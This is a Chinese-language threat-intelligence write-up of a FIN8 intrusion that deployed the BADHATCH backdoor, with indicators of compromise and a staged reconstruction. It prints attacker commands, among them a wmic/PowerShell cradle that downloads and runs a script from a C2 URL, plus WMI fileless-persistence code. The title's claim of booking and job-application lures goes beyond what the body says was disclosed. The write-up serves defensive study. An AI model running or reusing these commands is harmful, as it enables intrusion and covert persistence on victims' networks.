# [APT] FIN8针对零售餐饮酒店投递预订与求职带宏文档植入BADHATCH后门案

* **攻击类型**：APT 财务盗窃与内网横向渗透（鱼叉式社工钓鱼投放恶意载荷 → 无文件内存加载 → WMI 持久化与横向控制）
* **活跃时间与地区**：2021 年 3 月至 2021 年 7 月公开披露 · 美国、加拿大、南非、波多黎各、巴拿马及意大利；受波及行业涵盖保险、零售、科技、化工、金融服务及销售终端（POS）系统（Bitdefender 2021 年 7 月取证案例中至少 2 个用户账号遭攻陷，首次发现入侵痕迹位于一台数据库服务器）
* **涉事软件与样本**：
  * **恶意家族**：`BADHATCH` 后门（Bitdefender 检测命名：`Trojan.GenericKD.46463307`、`Trojan.GenericKD.46463302`、`Trojan.GenericKD.37075281`、`Trojan.GenericKD.37075888`）
  * **滥用合法工具与服务**：`nltest.exe`、`wmic.exe`、`cmd.exe`、`powershell.exe`、Impacket `wmiexec.py`、`Plink`（已知用于 RDP 隧道）、`sslip.io` 动态 IP 域名映射服务（用于自动签发 SSL 证书加密通信）
  * **C2 域名与 URL**：`104-168-237-21.sslip[.]io`（解析至 `104[.]168[.]237[.]21`，请求路径 `https://104-168-237-21.sslip[.]io/134af6`、`https://104-168-237-21.sslip[.]io/edaea0`）、`api-cdn[.]net`、`git-api[.]com`、`api-cdnw5[.]net`
  * **落地路径与持久化对象**：`C:\Windows\Temp\sldr.ps1`、`C:\Windows\Temp\s.ps1`、`C:\sldr.ps1`、`C:\Users\Public\s.ps1`、`C:\Windows\Temp\rdp.ps1`；WMI 命名空间对象 `root\cimv2\Win32_Base64Class`、`root\subscription\PerfData`、`root\subscription\PerfOs`
  * **样本 SHA-256**：
    * `ede6ca7c3c3aedeb70e8504e1df70988263aab60ac664d03995bce645dff0935`
    * `5b8b732d0bb708aa51ac7f8a4ff5ca5ea99a84112b8b22d13674da7a8ca18c28`
    * `4e73e9a546e334f0aee8da7d191c56d25e6360ba7a79dc02fe93efbd41ff7aa4`（下一阶段 x64 DLL 载荷）
    * `05236172591d843b15987de2243ff1bfb41c7b959d7c917949a7533ed60aafd9`（下一阶段 x86 DLL 载荷）
    * `edfd3ae4def3ddffb37bad3424eb73c17e156ba5f63fd1d651df2f5b8e34a6c7`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：初始接触与社工钓鱼突破

* **行为序列与强迫交互**：
  1. FIN8 针对金融服务、零售、POS 系统及保险、科技、化工等企业网络开展定向渗透；该团伙通常在长时间静默迭代工具链后，先对小范围目标开展试探性攻击，再扩大攻击规模。
  2. 在 Bitdefender 2021 年 7 月披露的客户应急取证事件中，安全团队最先在一台数据库服务器上发现入侵痕迹，并确认至少有 2 个用户账号已遭攻陷。
  3. 尽管该起取证事件中最初感染向量未能从现场日志完全还原，但 Bitdefender 研判，结合 FIN8 过往攻击模式，其初始突破极可能通过社会工程学与鱼叉式网络钓鱼邮件（如诱骗收件人打开恶意办公文档并交互执行）实现。
* **真实诱骗原话 / 界面文案**：原文未披露本次取证案例中的具体钓鱼邮件正文或文档提示文案（报告仅基于团伙过往 TTP 指出其采用社会工程学与鱼叉式钓鱼完成初始入侵）。

#### 阶段 2：域内侦察与离地攻击（Living off the Land）

* **行为序列与强迫交互**：
  1. 攻击者在获取数据库服务器立足点及受损账号凭据后，立即调用 Windows 原生命令行工具开展内网域信任关系与域控资产侦察，执行 `nltest.exe /domain_trusts` 与 `nltest.exe /dclist:<domain>` 枚举受信任域和域控制器列表。
  2. 侦察完成后，攻击者优先瞄准域控制器及内网关键服务器发起横向移动，首先调用 Windows 内置管理工具 `wmic.exe` 在远端主机创建 `cmd.exe` 进程并拉起无窗口策略绕过的 PowerShell 命令，试图从滥用合法服务 `sslip.io` 映射的 C2 地址（`https://104-168-237-21.sslip[.]io/134af6` 及 `/edaea0`）下载并内存执行加密脚本。
  3. 命令行预设的 `$pa='sys'` 参数用于指示恶意框架窃取 `lsass.exe` 或 `vmtoolsd.exe` 访问令牌并注入新建的 `svchost.exe -k netsvcs` 进程，`$pw` 则作为下载脚本的解密密钥。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：安全规则绕过与跨主机横向接管

* **行为序列与强迫交互**：
  1. 上述 `wmic.exe` 远程 PowerShell 下载命令被终端侧安全防护的命令行扫描机制拦截后，FIN8 迅速切换攻击工具以规避命令行检测。
  2. 攻击者改用 Impacket 工具包中的 `wmiexec.py`（直接利用已获取的合法账号凭据与目标主机建立连接执行命令，不在目标主机额外安装服务或代理），在受影响主机上留下典型输出重定向痕迹（`\ 1> \\127.0.0.1\ADMIN$\__1621898828.3311949 2>&1`）。
  3. 经反复试探绕过部署的安全控制措施后，攻击者成功接管多台服务器，并投放 `C:\Windows\Temp\rdp.ps1` 脚本（研判用于建立类似 Plink 的 RDP 隧道以维持交互式远程控制）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：WMI 无文件持久化与 BADHATCH 载荷驻留

* **行为序列与强迫交互**：
  1. 在横向控制域控制器及其他关键服务器后，攻击者通过 `cmd.exe /Q /c powershell.exe -nop -ep bypass -c C:\sldr.ps1 B4a0f3AE251b7689CFdDe1 ...` 执行加载脚本 `sldr.ps1`。
  2. `sldr.ps1` 使用命令行首参 `B4a0f3AE251b7689CFdDe1` 对内置的 RC4 加密字节数组解密，根据目标系统架构（x86 或 x64）选择对应 .NET 二进制载荷，并在 WMI 中写入 3 个协同对象实现无文件持久化：
     - `root\cimv2\Win32_Base64Class`（`Prop` 属性存储加密 .NET 二进制载荷）；
     - `root\subscription\PerfData`（通过 `[System.Reflection.Assembly]::Load(...)` 从内存加载上述属性并调用 `[MSDAC.PerfOSChecker]::StartCheck()`）；
     - `root\subscription\PerfOs`（WMI 事件触发器，在系统开机运行 140 至 240 秒区间内自动唤醒执行）。
  3. `[MSDAC.PerfOSChecker]::StartCheck()` 运行后解密执行一段 Shellcode，继而向 `api-cdn[.]net`、`git-api[.]com`、`api-cdnw5[.]net` 请求下载下一阶段对应架构的未知恶意 DLL（x64 为 `4e73e9a546...`，x86 为 `0523617259...`；发现时 VirusTotal 检出率为 0）。
  4. 该 DLL 载荷驻留后收集计算机名与磁盘卷信息并回传上述 C2 域名，为后续渗透财务系统与 POS 网络铺路（本次取证中 Bitdefender MDR 团队协同客户在攻击完全展开前将其阻断）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **内网侦察与 WMIC 横向命令链**：
  ```bat
  nltest.exe /domain_trusts
  nltest.exe /dclist:<domain>
  wmic.exe /node:<target> process call create "cmd /c powershell.exe -nop -ep bypass -c $pw='b640a9c0e64704e1e202a07774613a29971fe5aa';$pa='sys';iex (New-Object System.Net.WebClient).DownloadString('https://104-168-237-21.sslip[.]io/134af6')"
  ```
* **Impacket `wmiexec.py` 持久化部署命令与文件落地形态**：
  ```bat
  cmd.exe cmd.exe /Q /c powershell.exe -nop -ep bypass -c C:\sldr.ps1 B4a0f3AE251b7689CFdDe1 1> \\127.0.0.1\ADMIN$\__1621898828.3311949 2>&1
  ```
* **WMI 事件订阅无文件持久化机制**：
  - 载荷存储类：`root\cimv2\Win32_Base64Class`（属性 `Prop`）
  - 内存反射执行命令（存储于 `root\subscription\PerfData`）：
    ```powershell
    powershell.exe -nop -c [System.Reflection.Assembly]::Load(([WmiClass]'root\cimv2:Win32_Base64Class').Properties['Prop'].Value);[MSDAC.PerfOSChecker]::StartCheck()
    ```
  - 系统启动延迟触发查询（存储于 `root\subscription\PerfOs`，开机 140–240 秒触发，规避沙箱短时检测）：
    ```sql
    SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System' AND TargetInstance.SystemUpTime >= 140 AND TargetInstance.SystemUpTime < 240
    ```
* **C2 隐蔽手法**：滥用合法免费域名服务 `sslip.io` 将原始 IP（`104[.]168[.]237[.]21`）映射为子域名以签发合法 TLS 证书；使用 RC4 加密内嵌脚本字节数组并由命令行传参动态解密，配合纯内存 .NET 程序集反射加载（Fileless）与 WMI 持久化规避静态文件查杀。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Fin8 Group is Back in Business with Improved BADHATCH Kit - Bitdefender](https://www.bitdefender.com/en-us/blog/labs/fin8-group-is-back-in-business-with-improved-badhatch-kit)
  * [Deep Dive Into A FIN8 Attack – A forensic investigation - Bitdefender](https://www.bitdefender.com/en-au/blog/businessinsights/deep-dive-into-a-fin8-attack-a-forensic-investigation)
